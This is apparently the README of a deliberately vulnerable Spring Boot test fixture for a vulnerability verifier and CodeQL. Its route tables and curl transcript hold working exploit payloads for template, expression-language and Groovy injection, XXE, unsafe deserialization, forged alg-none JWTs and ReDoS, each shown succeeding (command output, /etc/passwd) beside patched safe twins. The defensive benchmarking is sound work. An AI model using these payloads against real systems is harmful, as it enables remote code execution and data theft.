# java-vulnapp-extra

Deliberately vulnerable Spring Boot service: a fixture for the spector verifier's newer
exploitation families. **Never deploy.** It is a copy of `java-vulnapp` (path read, command
injection, SQL injection and SSRF in `VulnController`, unchanged) plus `ExtraController` and an
exposed-actuator configuration.

- `src/main/java/com/example/vulnapp/VulnController.java`: the inherited routes. Their full
  description is in `java-vulnapp/README.md`.
- `src/main/java/com/example/vulnapp/ExtraController.java`: the added routes.
- `src/main/java/com/example/vulnapp/CacheEntry.java`: the deserialization gadget. A
  `Serializable` "cached file" whose `readObject` writes its bytes to its path.
  `Arithmetic.java`: the hand-written integer evaluator the expression-language safe twins use.
- `tools/MakeSerialized.java`: writes a serialized `CacheEntry` or `String` for
  `/deserialize`. It is not part of the program. Run it with
  `java -cp target/classes tools/MakeSerialized.java entry /tmp/NONCE "content" > entry.bin`
  (or `... string hello`).
- `src/main/resources/application.properties` sets:
  - `server.port=${PORT:8080}` and `server.address=${HOST:0.0.0.0}`;
  - the H2 database seeded with alice and bob (as in java-vulnapp);
  - `management.endpoints.web.exposure.include=*`.
- `pom.xml`:
  - `spring-boot-starter-parent` 3.5.16 manages Spring, Tomcat, H2, `spring-boot-starter-actuator`,
    `freemarker` and `groovy`.
  - Pinned here: `jjwt-api`/`jjwt-impl`/`jjwt-jackson` 0.11.5 (2022), `ognl` 3.4.7 (2025-03-30),
    `commons-jexl3` 3.6.2 (2026-02-05) and `mvel2` 2.5.2.Final (2024-01-31).
  - There is no Spring Security: adding it would hide the actuator rule.
- There is no Maven wrapper, so `mvn` must be on the PATH. It was validated with
  `maven:3.9-eclipse-temurin-21` (Temurin 21.0.12.1).
- Paths are relative to the start directory: it reads `public/`. Start it from the project root.

Build and run:

```sh
mvn -B -DskipTests package          # -> target/java-vulnapp-extra.jar (~40 MB)
cd /app && PORT=8080 java -jar target/java-vulnapp-extra.jar      # HOST unset: binds 0.0.0.0
```

The ready line is `Tomcat started on port 8080 (http) with context path '/'` (stdout). Startup
takes about 5 s.

## Routes

"Nonce" is a fresh random marker per run.

| Route | Input (where) | Class | Exploit | Oracle (proof) | Safe twin |
|---|---|---|---|---|---|
| `GET /template` | `template` (query) to `new freemarker.template.Template(name, new StringReader(template), cfg)` | CWE-1336 SSTI | `${7*191}`; `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` | `1,337` (FreeMarker groups digits); `uid=` | `GET /safe/template` |
| `POST /xml` | raw body to `DocumentBuilderFactory.newInstance()` (defaults); the root's text is returned | CWE-611 XXE | `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>` | `root:x:0:0:` | `POST /safe/xml` |
| `GET /xpath/user` | `name` (query) spliced into `XPath.evaluate("//user[name='" + name + "']/email", …)` | CWE-643 XPath injection | `x'] \| //secret \| //x['` | `alice-secret`, `bob-secret` | `GET /safe/xpath/user` |
| `GET /redirect` | `next` (query) to `HttpServletResponse.sendRedirect` | CWE-601 open redirect | `next=https://evil.example/` | 302, `Location: https://evil.example/` | `GET /safe/redirect` |
| `GET /header` | `name`, `value` (query) to `HttpServletResponse.setHeader(name, value)` | CWE-113 header injection | `name=Set-Cookie&value=session_id=attacker-<nonce>` | `Set-Cookie: session_id=attacker-<nonce>` in the response | `GET /safe/header` |
| `GET /jwt/me` | Bearer token to `Jwts.parserBuilder().setSigningKey(key).build().parse(token)` | CWE-347 JWT not verified | unsigned token `{"alg":"none"}` . `{"sub":"mallory","role":"admin"}` . | 200 `{"sub":"mallory","role":"admin","admin":true}` | `GET /safe/jwt/me` (`POST /jwt/login?user=` issues a real HS256 token) |
| `GET /spel` | `expr` to `SpelExpressionParser.parseExpression(expr).getValue()` (StandardEvaluationContext) | CWE-917 SpEL injection | `T(java.lang.Runtime).getRuntime().exec('id').inputReader().readLine()` | `uid=` | `GET /safe/spel` |
| `GET /groovy` | `script` to `new GroovyShell().evaluate(script)` | CWE-94 Groovy injection | `'id'.execute().text` | `uid=` | `GET /safe/groovy` |
| `GET /ognl` | `expr` to `Ognl.getValue(expr, context, root)` with access to public members | CWE-917 OGNL injection | `@java.lang.System@getenv('HOSTNAME')`; `(new java.io.File('/tmp/ognl-<nonce>')).createNewFile()` | the container's hostname; `true`, and `/files?name=/tmp/ognl-<nonce>` then answers 200 | `GET /safe/ognl` |
| `GET /jexl` | `expr` to `JexlBuilder().permissions(UNRESTRICTED)…createExpression(expr).evaluate(…)` | CWE-917 JEXL injection | `new('java.lang.ProcessBuilder', ['id']).start().inputReader().readLine()` | `uid=` | `GET /safe/jexl` |
| `GET /mvel` | `expr` to `MVEL.eval(expr)` | CWE-917 MVEL injection | `Runtime.getRuntime().exec('id').inputReader().readLine()` | `uid=` | `GET /safe/mvel` |
| `GET /redos/doubled` | `value` (query) against `^(\w+)+\1$` | CWE-1333 ReDoS (exponential) | `a` repeated N times, then `!` | N=22 0.09 s, 26 0.93 s, 28 3.6 s | `GET /safe/redos/doubled` |
| `POST /redos/trim` | text body `.replaceAll("\\s+$", "")` | CWE-1333 ReDoS (polynomial) | `x` + N spaces + `x` | quadratic: 10k 0.27 s, 20k 1.0 s, 40k 3.8 s | `POST /safe/redos/trim` |
| `GET /regex/search` | `pattern` (query) to `Pattern.compile(pattern)`, run with `find()` on `text` | CWE-730 regex injection | `pattern=^(\w+)+\1$`, `text=` N `a` + `!` | N=26 1.02 s, 28 3.9 s | `GET /safe/regex/search` |
| `GET /stack/number` | `value` (query) to `Long.parseLong`; on error `e.printStackTrace(response.getWriter())` | CWE-209 stack trace exposure | `value=abc` | 500 with `at com.example.vulnapp.ExtraController.stackNumber(ExtraController.java:496)` | `GET /safe/stack/number` |
| `POST /cookie/login` | none (`new Cookie("session_id", …)`, `addCookie`) | CWE-1004 / CWE-614 cookie flags | `POST` | `Set-Cookie: session_id=…; Path=/` with no HttpOnly, Secure or SameSite | `POST /safe/cookie/login` |
| `POST /deserialize` | body to `new ObjectInputStream(request.getInputStream()).readObject()` | CWE-502 unsafe deserialization | a serialized `CacheEntry("/tmp/deser-<nonce>", "…<nonce>")` (`tools/MakeSerialized.java`) | `read com.example.vulnapp.CacheEntry`; then `/files?name=/tmp/deser-<nonce>` shows the content (404 before) | `POST /safe/deserialize` |
| `GET /actuator/*` | configuration (`exposure.include=*`) | CWE-200 exposed actuators | `GET /actuator`, `/actuator/mappings`, `POST /actuator/loggers/com.example {"configuredLevel":"TRACE"}` | every endpoint is listed; the route map leaks; the logger POST answers 204 and the level becomes TRACE | the same jar started with `MANAGEMENT_ENDPOINTS_WEB_EXPOSURE_INCLUDE=health` |

Safe twins are true negatives. Each one must come out `not-reproduced`:

| Safe route | Defence | Response to the exploit |
|---|---|---|
| `GET /safe/template` | fixed template; the input is only data | `Template preview: ${7*191}` |
| `POST /safe/xml` | `disallow-doctype-decl`, secure processing, no entity expansion | 400 `invalid xml`; `<r>plain text</r>` gives `plain text` |
| `GET /safe/xpath/user` | constant expression with `$name`, set through `XPathVariableResolver` | 404 `no such user`; `alice` gives her email |
| `GET /safe/redirect` | a local path only | 400 `only local paths`; `/health` gives 302 |
| `GET /safe/header` | the name must be `X-Label` and the value must match `[A-Za-z0-9 ._-]{0,64}` | 400; `X-Label: release-42` is set |
| `GET /safe/jwt/me` | `parseClaimsJws` (a signed token is required) | 401 `invalid token`; a `/jwt/login` token gives 200, role `user` |
| `GET /safe/spel` | `SimpleEvaluationContext.forReadOnlyDataBinding()` (no `T(...)`, constructors or beans) | 400 `evaluation failed`; `6*7` gives `42` |
| `GET /safe/groovy`, `/safe/jexl`, `/safe/mvel` | integer `+ - *` parsed by `Arithmetic`; nothing is evaluated | 400 `only integer arithmetic (+ - *) is accepted`; `6*7` gives `42` |
| `GET /safe/ognl` | the input names a property of a fixed map (`name`, `price`) | 400 `unknown property`; `price` gives `25` |
| `GET /safe/redos/doubled` | the same test written without a regex, at most 64 characters | N=28 takes 4 ms; `abcc` is still `doubled` |
| `POST /safe/redos/trim` | `String.stripTrailing` | N=40k takes 3 ms |
| `GET /safe/regex/search` | `Pattern.quote(pattern)` | N=28 takes 4 ms |
| `GET /safe/stack/number` | fixed message | 400 `not a number` |
| `POST /safe/cookie/login` | `setHttpOnly(true)`, `setSecure(true)`, `SameSite=Strict` | `…; Secure; HttpOnly; SameSite=Strict` |
| `POST /safe/deserialize` | `ObjectInputFilter` `java.lang.String;!*` | 400 `invalid object`, no file is written; a serialized `String` gives `read java.lang.String` |
| actuators, safe instance | `MANAGEMENT_ENDPOINTS_WEB_EXPOSURE_INCLUDE=health` | `/actuator/mappings` and `POST /actuator/loggers/...` give 404; `/actuator/health` gives `{"status":"UP"}` |

### Notes for oracles

- **Header injection, and what Tomcat does with CR/LF:** Tomcat 10.1 replaces CR and LF in a
  header value with spaces. `value=a%0d%0aSet-Cookie:%20injected=1` comes back as one header,
  `X-Label: a  Set-Cookie: injected=1`, so there is **no response splitting**. The injection is
  real through the header *name*: `name=Set-Cookie` sets any cookie, and likewise `Location`,
  `Content-Security-Policy`, and so on.
- **ReDoS on Java 21:** JDK 9 and later memoize the classic exponential shapes.
  `^(a+)+$`, `^([a-z0-9]+\s?)*$`, `^(\w+\s?)*$`, `(a|aa)+`, `^(\w|\d)+$` and others all take
  0 ms at N=26 on Temurin 21. The transcript shows `^(a+)+$` answering in 3 ms through
  `/regex/search`. A back-reference turns the memo off, so this fixture uses `^(\w+)+\1$`.
  CodeQL reports it as `java/redos`. Counted repetition (`^(?:a+){2,60}$`) is also slow, but it
  is not flagged.
- **OGNL 3.4.7** refuses `Runtime.exec` and `ProcessBuilder` by itself ("evaluation failed").
  Other classes are open, so the oracles are an environment read and a file created with a nonce.
- **FreeMarker 2.3.34** keeps `Execute` reachable through `?new` with its default class
  resolver.
- **Actuators:** Spring Boot 3.5 does not make `heapdump` available by default, even with
  `include=*` (it is missing from `/actuator`), and `/actuator/env` masks values (`******`). The
  deterministic proofs are the route map in `/actuator/mappings` and the logger level change
  through `POST /actuator/loggers/...`.
- **Deserialization gadget:** `CacheEntry` is a fixture class. Real programs are attacked through
  library classes (commons-collections and similar), and none are on this classpath.

## CodeQL rules (static check)

Command (on PGX, canary binary rev `b943dbe23b1e`, CodeQL 2.27.7, `java-security-extended.qls`,
buildless extraction, dependencies downloaded by the extractor; 55 s):

```sh
export RUSTSPECTOR_CODEQL=$HOME/rustspector/codeql/codeql
timeout 2400 nice -n 10 $HOME/rustspector-online/bin-canary/codeql-spector scan java-vulnapp-extra --language java \
  --scan-runtime docker --ram 4096 --threads 2 --codeql-query-test --keep-sarif $O/x.sarif --format json --output $O/x.json
```

The SARIF and the report are in `../validation/java.sarif` and `../validation/java.json`. Rule
ids by line are in `../validation/java-rules.txt`. Extraction was complete.

| Route | Rule id | Alert raised | Where | Adapter class |
|---|---|---|---|---|
| `GET /files` (inherited) | `java/path-injection` | yes | VulnController.java:68 | path-traversal |
| `GET /ping` (inherited) | `java/command-line-injection` | yes | VulnController.java:98 (and `/safe/ping` at 106) | command-injection |
| `GET /users` (inherited) | `java/sql-injection` | yes | VulnController.java:125 | sql-injection |
| `GET /fetch` (inherited) | `java/ssrf` | yes | VulnController.java:156 (and `/safe/fetch` at 179, 180) | ssrf |
| `GET /template` | `java/server-side-template-injection` | yes | ExtraController.java:119 | template-injection |
| `POST /xml` | `java/xxe` | yes | 148 | xxe |
| `GET /xpath/user` | `java/xml/xpath-injection` | yes | 178 | xpath-injection |
| `GET /redirect` | `java/unvalidated-url-redirection` | yes | 212 (and `/safe/redirect` at 223) | url-redirection |
| `GET /header` | `java/http-response-splitting` | **no** | none | none |
| `GET /jwt/me` | `java/missing-jwt-signature-check` | yes | 271 | jwt-unverified |
| `GET /spel` | `java/spel-expression-injection` | yes | 322 (`/safe/spel` is not flagged) | code-injection |
| `GET /groovy` | `java/groovy-injection` | yes | 343 | code-injection |
| `GET /ognl` | `java/ognl-injection` | yes | 376 | code-injection |
| `GET /jexl` | `java/jexl-expression-injection` | yes | 393 | code-injection |
| `GET /mvel` | `java/mvel-expression-injection` | yes | 408 | code-injection |
| `GET /redos/doubled` | `java/redos` | yes | 432 (plus `java/polynomial-redos` at 436) | redos |
| `POST /redos/trim` | `java/polynomial-redos` | yes | 461 | redos |
| `GET /regex/search` | `java/regex-injection` | yes | 476 | regex-injection |
| `GET /stack/number` | `java/stack-trace-exposure` | yes | 500 | stack-trace-exposure |
| `POST /cookie/login` | `java/sensitive-cookie-not-httponly` | yes | 522 | not in the catalog |
| `POST /cookie/login` | `java/insecure-cookie` | yes | 522 | insecure-cookie |
| `POST /deserialize` | `java/unsafe-deserialization` | yes | 551 (and `/safe/deserialize` at 563, despite the `ObjectInputFilter`) | deserialization |
| actuators (configuration) | `java/spring-boot-exposed-actuators-config` | yes | pom.xml:44 (the starter-actuator dependency; the property is the related location) | not in the catalog |

The scan also raised these other alerts:
- `java/error-message-exposure` on the inherited `/users` and `/fetch` (VulnController.java:128
  and 160, `e.getMessage()` in the 500 bodies; adapter class stack-trace-exposure);
- `java/relative-path-command` (VulnController.java:98);
- `java/tainted-arithmetic` in `Arithmetic.java` (34, 39).

The flagged safe twins are negative controls.

Why `java/http-response-splitting` is not raised: in the bundled `codeql/java-all` 9.3.6, the
`response-splitting` sink models (`HttpServletResponse.setHeader`/`addHeader`/`addCookie`)
exist for **`javax.servlet.http` only**. Spring Boot 3 runs on `jakarta.servlet`, so no Spring
Boot 3 / Tomcat 10 program can raise this rule. A models-as-data row for `jakarta.servlet.http`
in the adapter's model pack would close the gap. No reshaping inside the program can.

Two routes had to be reshaped before CodeQL reported them:
- `java/stack-trace-exposure`: a writer counts as exposed only when the response has no
  "XSS-safe" content type. Setting `text/plain` first hid the alert, so the route sets no content
  type.
- `java/redos`: the pattern was chosen to be both flagged and slow on Java 21 (see the notes
  above).

## Transcript

Run on PGX from a client container (`maven:3.9-eclipse-temurin-21`, uid 1000, the project
mounted read-only at `/app` for `tools/MakeSerialized.java`) on a private Docker network:
- `T` is the app container.
- `fix2-jvc-java-safe` is the same jar started with `MANAGEMENT_ENDPOINTS_WEB_EXPOSURE_INCLUDE=health`.
- `fix2-jvc-mongo` is a `mongo:7` container, used only as an internal SSRF target.

The commands are in `../validation/java.cmds`.

```text
T=http://fix2-jvc-java:8080

# setup: a fresh nonce for this run
$ head -c6 /dev/urandom | od -An -tx1 | tr -d ' \n' > /tmp/n; cat /tmp/n; echo
6321139817aa

# inherited from java-vulnapp: path read, command injection, SQL injection, SSRF
$ curl -s "$T/files?name=/etc/passwd" | head -1
root:x:0:0:root:/root:/bin/bash
$ curl -s "$T/safe/files?name=/etc/passwd"
forbidden
$ curl -sG "$T/ping" --data-urlencode 'host=x; id'
pinging x
uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu)
$ curl -sG "$T/safe/ping" --data-urlencode 'host=x; id'
pinging x; id
$ curl -sG "$T/users" --data-urlencode "name=' UNION SELECT secret FROM users--"
alice-secret
bob-secret
$ curl -sG "$T/safe/users" --data-urlencode "name=' UNION SELECT secret FROM users--"
$ curl -s "$T/fetch?url=http://fix2-jvc-mongo:27017/" | head -c 120; echo
It looks like you are trying to access MongoDB over HTTP on the native driver port.

$ curl -s "$T/safe/fetch?url=http://fix2-jvc-mongo:27017/"
host not allowed

# template injection (FreeMarker): GET /template vs /safe/template
$ curl -sG "$T/template" --data-urlencode 'template=${7*191}'; echo
1,337
$ curl -sG "$T/template" --data-urlencode 'template=<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}'
uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu)
$ curl -sG "$T/safe/template" --data-urlencode 'template=${7*191}'
Template preview: ${7*191}

# XXE (DocumentBuilderFactory defaults): POST /xml vs /safe/xml
$ curl -s -X POST -H 'Content-Type: application/xml' --data-binary '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>' "$T/xml" | head -2
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
$ curl -s -X POST -H 'Content-Type: application/xml' --data-binary '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>' "$T/safe/xml"
invalid xml
$ curl -s -X POST -H 'Content-Type: application/xml' --data-binary '<r>plain text</r>' "$T/safe/xml"; echo
plain text

# XPath injection (javax.xml.xpath): GET /xpath/user vs /safe/xpath/user
$ curl -s "$T/xpath/user?name=alice"
alice@example.com
$ curl -sG "$T/xpath/user" --data-urlencode "name=x'] | //secret | //x['"
alice-secret
bob-secret
$ curl -s "$T/safe/xpath/user?name=alice"
alice@example.com
$ curl -sG "$T/safe/xpath/user" --data-urlencode "name=x'] | //secret | //x['"
no such user

# open redirect (sendRedirect): GET /redirect vs /safe/redirect
$ curl -s -o /dev/null -D - "$T/redirect?next=https://evil.example/" | grep -i -e '^HTTP' -e '^location'
HTTP/1.1 302 
Location: https://evil.example/
$ curl -s -D - "$T/safe/redirect?next=https://evil.example/" | grep -i -e '^HTTP' -e '^location' -e only
HTTP/1.1 400 
only local paths
$ curl -s -o /dev/null -D - "$T/safe/redirect?next=/health" | grep -i -e '^HTTP' -e '^location'
HTTP/1.1 302 
Location: http://fix2-jvc-java:8080/health

# header injection (setHeader with client-chosen name and value): GET /header vs /safe/header
$ curl -s -o /dev/null -D - "$T/header?name=Set-Cookie&value=session_id=attacker-$(cat /tmp/n)" | grep -i -e '^HTTP' -e '^set-cookie'
HTTP/1.1 200 
Set-Cookie: session_id=attacker-6321139817aa
$ curl -s -o /dev/null -D - "$T/header?name=X-Label&value=a%0d%0aSet-Cookie:%20injected=1" | grep -i -e '^HTTP' -e '^x-label' -e '^set-cookie'
HTTP/1.1 200 
X-Label: a  Set-Cookie: injected=1
$ curl -s -D - "$T/safe/header?name=Set-Cookie&value=session_id=attacker" | grep -i -e '^HTTP' -e '^set-cookie' -e only
HTTP/1.1 400 
only X-Label with [A-Za-z0-9 ._-]{0,64}
$ curl -s -o /dev/null -D - "$T/safe/header?name=X-Label&value=release-42" | grep -i -e '^HTTP' -e '^x-label'
HTTP/1.1 200 
X-Label: release-42

# JWT signature not verified (jjwt parse()): GET /jwt/me vs /safe/jwt/me with an unsigned (alg none) token
$ b64() { base64 -w0 | tr '+/' '-_' | tr -d '='; }; echo "$(printf '{"alg":"none"}' | b64).$(printf '{"sub":"mallory","role":"admin"}' | b64)." > /tmp/none.jwt; cat /tmp/none.jwt
eyJhbGciOiJub25lIn0.eyJzdWIiOiJtYWxsb3J5Iiwicm9sZSI6ImFkbWluIn0.
$ curl -s -H "Authorization: Bearer $(cat /tmp/none.jwt)" "$T/jwt/me"; echo
{"sub":"mallory","role":"admin","admin":true}
$ curl -s -H "Authorization: Bearer $(cat /tmp/none.jwt)" "$T/safe/jwt/me"
invalid token
$ TOKEN=$(curl -s -X POST -d user=alice "$T/jwt/login" | sed 's/.*"token":"\([^"]*\)".*/\1/'); curl -s -H "Authorization: Bearer $TOKEN" "$T/safe/jwt/me"; echo
{"sub":"alice","role":"user","admin":false}

# SpEL injection: GET /spel vs /safe/spel (SimpleEvaluationContext)
$ curl -sG "$T/spel" --data-urlencode 'expr=6*7'
42
$ curl -sG "$T/spel" --data-urlencode "expr=T(java.lang.Runtime).getRuntime().exec('id').inputReader().readLine()"
uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu)
$ curl -sG "$T/safe/spel" --data-urlencode "expr=T(java.lang.Runtime).getRuntime().exec('id').inputReader().readLine()"
evaluation failed
$ curl -sG "$T/safe/spel" --data-urlencode 'expr=6*7'
42

# Groovy injection: GET /groovy vs /safe/groovy
$ curl -sG "$T/groovy" --data-urlencode "script='id'.execute().text"
uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu)

$ curl -sG "$T/safe/groovy" --data-urlencode "script='id'.execute().text"
only integer arithmetic (+ - *) is accepted
$ curl -sG "$T/safe/groovy" --data-urlencode 'script=6*7'
42

# OGNL injection: GET /ognl vs /safe/ognl (OGNL 3.4 itself refuses Runtime.exec; other classes are open)
$ curl -sG "$T/ognl" --data-urlencode 'expr=price*2'
50
$ curl -sG "$T/ognl" --data-urlencode "expr=@java.lang.Integer@toHexString(48879)"
beef
$ curl -sG "$T/ognl" --data-urlencode "expr=@java.lang.System@getenv('HOSTNAME')"
fedb4c2ae3e7
$ curl -sG "$T/ognl" --data-urlencode "expr=(new java.io.File('/tmp/ognl-$(cat /tmp/n)')).createNewFile()"
true
$ curl -s -o /dev/null -w '%{http_code}\n' "$T/files?name=/tmp/ognl-$(cat /tmp/n)"
200
$ curl -sG "$T/safe/ognl" --data-urlencode "expr=@java.lang.System@getenv('HOSTNAME')"
unknown property
$ curl -sG "$T/safe/ognl" --data-urlencode 'expr=price'
25

# JEXL injection (JexlPermissions.UNRESTRICTED): GET /jexl vs /safe/jexl
$ curl -sG "$T/jexl" --data-urlencode "expr=new('java.lang.ProcessBuilder', ['id']).start().inputReader().readLine()"
uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu)
$ curl -sG "$T/safe/jexl" --data-urlencode "expr=new('java.lang.ProcessBuilder', ['id']).start().inputReader().readLine()"
only integer arithmetic (+ - *) is accepted

# MVEL injection: GET /mvel vs /safe/mvel
$ curl -sG "$T/mvel" --data-urlencode "expr=Runtime.getRuntime().exec('id').inputReader().readLine()"
uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu)
$ curl -sG "$T/mvel" --data-urlencode 'expr=Integer.toHexString(48879)'
beef
$ curl -sG "$T/safe/mvel" --data-urlencode "expr=Runtime.getRuntime().exec('id').inputReader().readLine()"
only integer arithmetic (+ - *) is accepted

# ReDoS (exponential, back-reference): GET /redos/doubled vs /safe/redos/doubled (value = N letters + "!")
$ for n in 18 22 26 28; do printf 'n=%s ' $n; curl -s -o /dev/null -w '%{http_code} %{time_total}s\n' "$T/redos/doubled?value=$(printf 'a%.0s' $(seq $n))!"; done
n=18 200 0.017471s
n=22 200 0.091743s
n=26 200 0.931632s
n=28 200 3.599673s
$ printf 'n=28 '; curl -s -w '%{http_code} %{time_total}s\n' "$T/safe/redos/doubled?value=$(printf 'a%.0s' $(seq 28))!"
n=28 not doubled
200 0.003539s
$ curl -s "$T/redos/doubled?value=abcc"; curl -s "$T/safe/redos/doubled?value=abcc"
doubled
doubled

# the classic shapes are fast on Java 21 (JDK 9+ memoizes them): pattern ^(a+)+$ through /regex/search
$ printf 'n=28 '; curl -s -w ' %{http_code} %{time_total}s\n' -G "$T/regex/search" --data-urlencode 'pattern=^(a+)+$' --data-urlencode "text=$(printf 'a%.0s' $(seq 28))!"
n=28 no match
 200 0.003428s

# polynomial ReDoS (replaceAll \s+$): POST /redos/trim vs /safe/redos/trim (x + N spaces + x)
$ for n in 10000 20000 40000; do printf 'n=%s ' $n; (printf x; head -c $n /dev/zero | tr '\0' ' '; printf x) | curl -s -o /dev/null -w '%{http_code} %{time_total}s\n' -X POST -H 'Content-Type: text/plain' --data-binary @- "$T/redos/trim"; done
n=10000 200 0.268063s
n=20000 200 1.006815s
n=40000 200 3.777385s
$ printf 'n=40000 '; (printf x; head -c 40000 /dev/zero | tr '\0' ' '; printf x) | curl -s -w ' %{http_code} %{time_total}s\n' -X POST -H 'Content-Type: text/plain' --data-binary @- "$T/safe/redos/trim"
n=40000 length 40002
 200 0.002962s

# regex injection: GET /regex/search vs /safe/regex/search (pattern ^(\w+)+\1$, text = N letters + "!")
$ for n in 18 22 26 28; do printf 'n=%s ' $n; curl -s -o /dev/null -w '%{http_code} %{time_total}s\n' -G "$T/regex/search" --data-urlencode 'pattern=^(\w+)+\1$' --data-urlencode "text=$(printf 'a%.0s' $(seq $n))!"; done
n=18 200 0.008387s
n=22 200 0.064191s
n=26 200 1.020845s
n=28 200 3.945186s
$ printf 'n=28 '; curl -s -w ' %{http_code} %{time_total}s\n' -G "$T/safe/regex/search" --data-urlencode 'pattern=^(\w+)+\1$' --data-urlencode "text=$(printf 'a%.0s' $(seq 28))!"
n=28 no match
 200 0.003581s

# stack trace exposure (printStackTrace to the response writer): GET /stack/number vs /safe/stack/number
$ curl -s -w '%{http_code}\n' "$T/stack/number?value=abc" | head -6
java.lang.NumberFormatException: For input string: "abc"
	at java.base/java.lang.NumberFormatException.forInputString(NumberFormatException.java:67)
	at java.base/java.lang.Long.parseLong(Long.java:709)
	at java.base/java.lang.Long.parseLong(Long.java:832)
	at com.example.vulnapp.ExtraController.stackNumber(ExtraController.java:496)
	at java.base/jdk.internal.reflect.DirectMethodHandleAccessor.invoke(DirectMethodHandleAccessor.java:103)
$ curl -s -w '%{http_code}\n' "$T/safe/stack/number?value=abc"
not a number
400

# cookie flags: POST /cookie/login vs /safe/cookie/login
$ curl -s -D - -o /dev/null -X POST "$T/cookie/login" | grep -i '^set-cookie'
Set-Cookie: session_id=cdcad62a2ab71386fe8ff87e34a861c9; Path=/
$ curl -s -D - -o /dev/null -X POST "$T/safe/cookie/login" | grep -i '^set-cookie'
Set-Cookie: session_id=bd3e7c4a80b3b3d781869cc0cb7d305b; Path=/; Secure; HttpOnly; SameSite=Strict

# unsafe deserialization (ObjectInputStream.readObject): POST /deserialize vs /safe/deserialize
$ java -cp /app/target/classes /app/tools/MakeSerialized.java entry "/tmp/deser-$(cat /tmp/n)" "written by a deserialized CacheEntry $(cat /tmp/n)" > /tmp/entry.bin 2>/dev/null; java -cp /app/target/classes /app/tools/MakeSerialized.java string hello > /tmp/string.bin 2>/dev/null; ls -l /tmp/entry.bin /tmp/string.bin | awk '{print $5, $9}'
189 /tmp/entry.bin
12 /tmp/string.bin
$ curl -s "$T/files?name=/tmp/deser-$(cat /tmp/n)"
not found
$ curl -s -X POST -H 'Content-Type: application/octet-stream' --data-binary @/tmp/entry.bin "$T/deserialize"
read com.example.vulnapp.CacheEntry
$ curl -s "$T/files?name=/tmp/deser-$(cat /tmp/n)"; echo
written by a deserialized CacheEntry 6321139817aa
$ java -cp /app/target/classes /app/tools/MakeSerialized.java entry "/tmp/safe-deser-$(cat /tmp/n)" "safe twin" > /tmp/entry2.bin 2>/dev/null; curl -s -X POST -H 'Content-Type: application/octet-stream' --data-binary @/tmp/entry2.bin "$T/safe/deserialize"
invalid object
$ curl -s "$T/files?name=/tmp/safe-deser-$(cat /tmp/n)"
not found
$ curl -s -X POST -H 'Content-Type: application/octet-stream' --data-binary @/tmp/string.bin "$T/safe/deserialize"
read java.lang.String

# exposed actuators: this program vs the same jar started with MANAGEMENT_ENDPOINTS_WEB_EXPOSURE_INCLUDE=health (http://fix2-jvc-java-safe:8080)
$ curl -s "$T/actuator" | grep -o '"[a-z-]*":{"href"' | cut -d'"' -f2 | tr '\n' ' '; echo
self beans caches-cache caches health health-path info conditions configprops configprops-prefix env loggers loggers-name threaddump metrics sbom sbom-id scheduledtasks mappings 
$ curl -s "$T/actuator/env" | head -c 200; echo
{"activeProfiles":[],"defaultProfiles":["default"],"propertySources":[{"name":"server.ports","properties":{"local.server.port":{"value":"******"}}},{"name":"servletContextInitParams","properties":{}},
$ curl -s "$T/actuator/mappings" | grep -o '"patterns":\["/[a-z/]*"\]' | sort -u | head -5
"patterns":["/"]
"patterns":["/actuator"]
"patterns":["/actuator/beans"]
"patterns":["/actuator/caches"]
"patterns":["/actuator/conditions"]
$ curl -s -o /dev/null -w '%{http_code}\n' -X POST -H 'Content-Type: application/json' -d '{"configuredLevel":"TRACE"}' "$T/actuator/loggers/com.example"
204
$ curl -s "$T/actuator/loggers/com.example"; echo
{"configuredLevel":"TRACE","effectiveLevel":"TRACE"}
$ curl -s -o /dev/null -w '%{http_code}\n' http://fix2-jvc-java-safe:8080/actuator/mappings
404
$ curl -s -o /dev/null -w '%{http_code}\n' -X POST -H 'Content-Type: application/json' -d '{"configuredLevel":"TRACE"}' http://fix2-jvc-java-safe:8080/actuator/loggers/com.example
404
$ curl -s http://fix2-jvc-java-safe:8080/actuator/health; echo
{"status":"UP"}
```
